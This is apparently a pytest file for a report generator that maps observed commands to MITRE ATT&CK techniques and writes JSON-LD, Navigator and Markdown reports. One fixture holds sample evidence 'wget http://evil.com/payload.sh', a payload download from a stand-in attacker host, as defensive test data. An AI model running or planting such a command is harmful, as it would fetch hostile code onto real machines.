"""
Tests for the Report Generator module.
"""

import pytest
import json
from unittest.mock import MagicMock
from mitre_auto_mapper.report_generator import ReportGenerator


class TestReportGenerator:
    """Test cases for ReportGenerator."""

    @pytest.fixture
    def generator(self, tmp_path):
        return ReportGenerator(output_dir=str(tmp_path / "reports"))

    @pytest.fixture
    def sample_mappings(self):
        """Create sample technique mappings."""
        mapping1 = MagicMock()
        mapping1.technique_id = "T1105"
        mapping1.technique_name = "Ingress Tool Transfer"
        mapping1.tactic = "Command and Control"
        mapping1.confidence = 0.87
        mapping1.evidence = {"command": "wget http://evil.com/payload.sh"}
        mapping1.diamond_model = {
            "adversary": "unknown",
            "capability": "T1105",
            "infrastructure": "http://evil.com",
            "victim": "web-server"
        }
        mapping1.kill_chain_phase = "c2"
        mapping1.context_features = {"has_url": True}

        mapping2 = MagicMock()
        mapping2.technique_id = "T1053.003"
        mapping2.technique_name = "Scheduled Task/Job: Cron"
        mapping2.tactic = "Persistence"
        mapping2.confidence = 0.94
        mapping2.evidence = {"command": "crontab -l"}
        mapping2.diamond_model = {
            "adversary": "unknown",
            "capability": "T1053.003",
            "infrastructure": "local",
            "victim": "web-server"
        }
        mapping2.kill_chain_phase = "installation"
        mapping2.context_features = {"is_cron_dir": True}

        return [mapping1, mapping2]

    def test_generate_json_ld(self, generator, sample_mappings):
        """Test JSON-LD report generation."""
        report = generator.generate_json_ld(sample_mappings)

        assert "@context" in report
        assert report["@type"] == "Report"
        assert len(report["attack_patterns"]) == 2
        assert report["summary"]["total_techniques"] == 2
        assert report["summary"]["mean_confidence"] == pytest.approx(0.905, abs=0.01)

    def test_generate_navigator_layer(self, generator, sample_mappings):
        """Test ATT&CK Navigator layer generation."""
        layer = generator.generate_navigator_layer(
            sample_mappings,
            layer_name="Test Layer",
            domain="enterprise"
        )

        assert layer["name"] == "Test Layer"
        assert layer["domain"] == "mitre-attack-enterprise"
        assert len(layer["techniques"]) == 2

        # Check technique formatting
        tech = layer["techniques"][0]
        assert "techniqueID" in tech
        assert "score" in tech
        assert tech["score"] == 87  # confidence * 100

    def test_generate_markdown(self, generator, sample_mappings):
        """Test Markdown report generation."""
        md = generator.generate_markdown(sample_mappings, title="Test Report")

        assert "# Test Report" in md
        assert "T1105" in md
        assert "T1053.003" in md
        assert "Diamond Model Analysis" in md

    def test_save_report_json(self, generator, sample_mappings):
        """Test saving JSON report."""
        report = generator.generate_json_ld(sample_mappings)
        path = generator.save_report(report, "test_report", "json")

        assert path.exists()
        with open(path) as f:
            loaded = json.load(f)
        assert loaded["@type"] == "Report"

    def test_save_report_md(self, generator, sample_mappings):
        """Test saving Markdown report."""
        report = generator.generate_markdown(sample_mappings)
        path = generator.save_report(report, "test_report", "md")

        assert path.exists()
        content = path.read_text()
        assert "#" in content
